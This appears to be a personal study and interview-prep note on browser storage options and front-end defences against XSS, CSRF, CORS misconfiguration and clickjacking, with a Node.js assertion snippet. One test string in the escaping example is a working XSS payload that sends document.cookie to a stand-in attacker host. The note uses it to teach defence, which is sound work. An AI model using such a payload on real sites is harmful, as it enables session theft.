# Browser Storage and Front-End Security

**Subject:** Web and Full-Stack Fundamentals · **Status:** Draft · **Asked by:** both

## One-Minute Answer

Browsers offer several places to keep data. **Cookies** (about 4 KB each) are sent automatically with every request to
their domain, so they suit session ids; mark them `HttpOnly` (no JavaScript access), `Secure` (HTTPS only) and
`SameSite` (limits cross-site sending). **`localStorage`** (around 5 MB, persists) and **`sessionStorage`** (per tab,
cleared when it closes) are simple synchronous string stores readable by any script on the page, so never put tokens
there. **IndexedDB** is an asynchronous database for large structured data and offline apps; the **Cache API** stores
responses for service workers. Security on the front end is mostly about **XSS** (stop injected script: escape output,
avoid raw HTML, set a **Content-Security-Policy**), **CSRF** (stop forged requests: `SameSite` cookies and CSRF tokens),
understanding **CORS** (the browser's rule for reading cross-origin responses, not an access-control system), and
**clickjacking** (`frame-ancestors`).

## Core Idea

| Storage | Capacity | Lifetime | Sent to server? | Readable by JS? | Use for |
|---|---|---|---|---|---|
| Cookie | ~4 KB | Until expiry or session end | Yes, automatically | Not if `HttpOnly` | Session ids, small preferences |
| `localStorage` | ~5 MB per origin | Until cleared | No | Yes | Non-sensitive preferences, drafts |
| `sessionStorage` | ~5 MB | Until the tab closes | No | Yes | Per-tab wizard state |
| IndexedDB | Large (quota-based) | Until cleared or evicted | No | Yes (async) | Offline data, big datasets |
| Cache API | Large | Until cleared | No | Yes (service worker) | Offline responses, PWA assets |

## Details

### Escaping, cookies and CORS decisions, checked in Node.js

```javascript
const assert = require('node:assert');

// XSS: untrusted text must be escaped before it is inserted as HTML.
const escapeHtml = s => s.replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const comment = '<img src=x onerror="fetch(`https://evil.example/?c=`+document.cookie)">';
const safe = `<p>${escapeHtml(comment)}</p>`;
assert.ok(!safe.includes('<img') && safe.includes('&lt;img'));        // displayed as text, not executed

// A session cookie with the protective attributes
function sessionCookie(id) {
  return [`sid=${id}`, 'HttpOnly', 'Secure', 'SameSite=Lax', 'Path=/', 'Max-Age=1800'].join('; ');
}
const header = sessionCookie('a1b2c3');
for (const attr of ['HttpOnly', 'Secure', 'SameSite=Lax']) assert.ok(header.includes(attr));

// CORS: the server tells the browser which origins may READ its responses.
const ALLOWED = new Set(['https://app.example.com']);
function corsHeaders(origin, method) {
  if (!ALLOWED.has(origin)) return {};                                 // the browser will block the read
  const headers = { 'Access-Control-Allow-Origin': origin, 'Access-Control-Allow-Credentials': 'true', Vary: 'Origin' };
  if (method === 'OPTIONS') Object.assign(headers, { 'Access-Control-Allow-Methods': 'GET, POST, PUT', 'Access-Control-Max-Age': '600' });
  return headers;
}
assert.strictEqual(corsHeaders('https://app.example.com', 'GET')['Access-Control-Allow-Origin'], 'https://app.example.com');
assert.deepStrictEqual(corsHeaders('https://evil.example', 'GET'), {});
assert.ok('Access-Control-Allow-Methods' in corsHeaders('https://app.example.com', 'OPTIONS'));   // preflight answer

// SameSite=Lax: cookies go on top-level navigations, not on cross-site POSTs or embedded requests.
const sendsCookie = (sameSite, crossSite, method, topLevelNavigation) =>
  !crossSite || sameSite === 'None' || (sameSite === 'Lax' && method === 'GET' && topLevelNavigation);
assert.strictEqual(sendsCookie('Lax', true, 'POST', false), false);    // a forged cross-site form POST: no cookie
assert.strictEqual(sendsCookie('Lax', true, 'GET', true), true);       // following a link to the site: logged in
assert.strictEqual(sendsCookie('Strict', true, 'GET', true), false);
```

### The defences, layer by layer

* **XSS:** let the framework escape (React escapes text by default; avoid `dangerouslySetInnerHTML`, `innerHTML` and
  `eval`); sanitize any HTML you must render (DOMPurify); set a **Content-Security-Policy** such as
  `default-src 'self'; script-src 'self'` so injected inline scripts do not run; keep session cookies `HttpOnly`.
* **CSRF:** `SameSite=Lax` or `Strict` cookies, anti-CSRF tokens for state-changing requests, checking the `Origin`
  header, and never changing state on `GET`.
* **CORS:** the **same-origin policy** stops a page from reading responses from another origin; CORS headers relax it
  for chosen origins. Non-simple requests (custom headers, JSON bodies, `PUT`/`DELETE`) trigger an `OPTIONS`
  **preflight**. Never reflect any origin with credentials allowed. CORS does not stop non-browser clients, so APIs still
  need authentication.
* **Clickjacking:** `Content-Security-Policy: frame-ancestors 'self'` (or `X-Frame-Options: DENY`) stops other sites
  framing yours.
* **Transport:** HTTPS everywhere, `Strict-Transport-Security` (HSTS) so browsers refuse plain HTTP.
* **Third-party code:** Subresource Integrity (`integrity="sha384-..."`) on CDN scripts; audit dependencies.
* **Secrets:** anything shipped to the browser (bundles, environment variables exposed to the client) is public.

## Interview Questions

### Q: Cookies vs localStorage vs sessionStorage?

Cookies are small, sent with every request to their domain, and can be made inaccessible to JavaScript with `HttpOnly`,
which makes them right for session identifiers. `localStorage` holds a few megabytes per origin, persists until
cleared, is never sent automatically and is readable by any script; `sessionStorage` is the same but scoped to one tab
and cleared when it closes. Use storage APIs for non-sensitive client state and cookies for authentication.

*Follow-ups:* why not store a JWT in `localStorage` (any XSS can read and exfiltrate it).

### Q: What is CORS, and why do you get CORS errors?

Browsers enforce the same-origin policy: scripts from one origin cannot read responses from another. CORS lets a server
opt in by returning `Access-Control-Allow-Origin` (and, for non-simple requests, answering an `OPTIONS` preflight with
allowed methods and headers). A CORS error means the browser received a response but blocked your code from reading it
because those headers were missing or did not match. Fix it on the server's allow-list, not in the client.

*Follow-ups:* why can `curl` call the same API fine (CORS is enforced only by browsers).

### Q: XSS vs CSRF, and how do you prevent each?

XSS injects script into your page so it runs with the user's session; prevent it by escaping output, avoiding raw HTML,
sanitizing when you must render HTML, a strict Content-Security-Policy and `HttpOnly` cookies. CSRF tricks the user's
browser into sending an authenticated request from another site; prevent it with `SameSite` cookies, anti-CSRF tokens,
`Origin` checks and no state changes on `GET`.

*Follow-ups:* does a CSRF token help against XSS (no: script running on your page can read the token).

### Q: What does a Content-Security-Policy do?

It is a response header listing which sources the page may load scripts, styles, images, frames and connections from.
A policy without `'unsafe-inline'` blocks injected inline scripts and `eval`, so an XSS payload that gets into the page
usually cannot run, and `frame-ancestors` controls who may frame the page. Start in report-only mode, then enforce.

*Follow-ups:* what are nonces (a random value per response that marks your own inline scripts as allowed).

## Gotchas

* `Access-Control-Allow-Origin: *` cannot be combined with credentials, and reflecting the request's origin defeats the
  point.
* `SameSite=None` requires `Secure`.
* `localStorage` is synchronous and blocks the main thread for large values.
* Escaping for HTML is not enough inside JavaScript, URLs or CSS contexts; each needs its own encoding.

## Where I Used It

[CollabBoard](https://github.com/Surge77/collabboard) uses Auth.js session cookies for OAuth sign-in. Its React
components rely on React's default escaping, with no raw HTML from users.

## Related

* [Web index](README.md)
* Previous: [Authentication: Sessions, JWT and OAuth](07_Auth_Sessions_JWT_OAuth.md)
* [Computer Networks: HTTPS, TLS and Web Security](../Computer_Networks/09_TLS_and_Web_Security.md)
* [Computer Networks: HTTP and REST](../Computer_Networks/08_HTTP_and_REST.md) for caching and CORS basics.

## Sources

MDN, "Using HTTP cookies", "Web Storage API", "IndexedDB API", "Cross-Origin Resource Sharing (CORS)" and
"Content-Security-Policy". OWASP Cheat Sheet Series: "Cross Site Scripting Prevention", "Cross-Site Request Forgery
Prevention", "HTML5 Security" and "Clickjacking Defense". RFC 6265bis (cookies, SameSite).
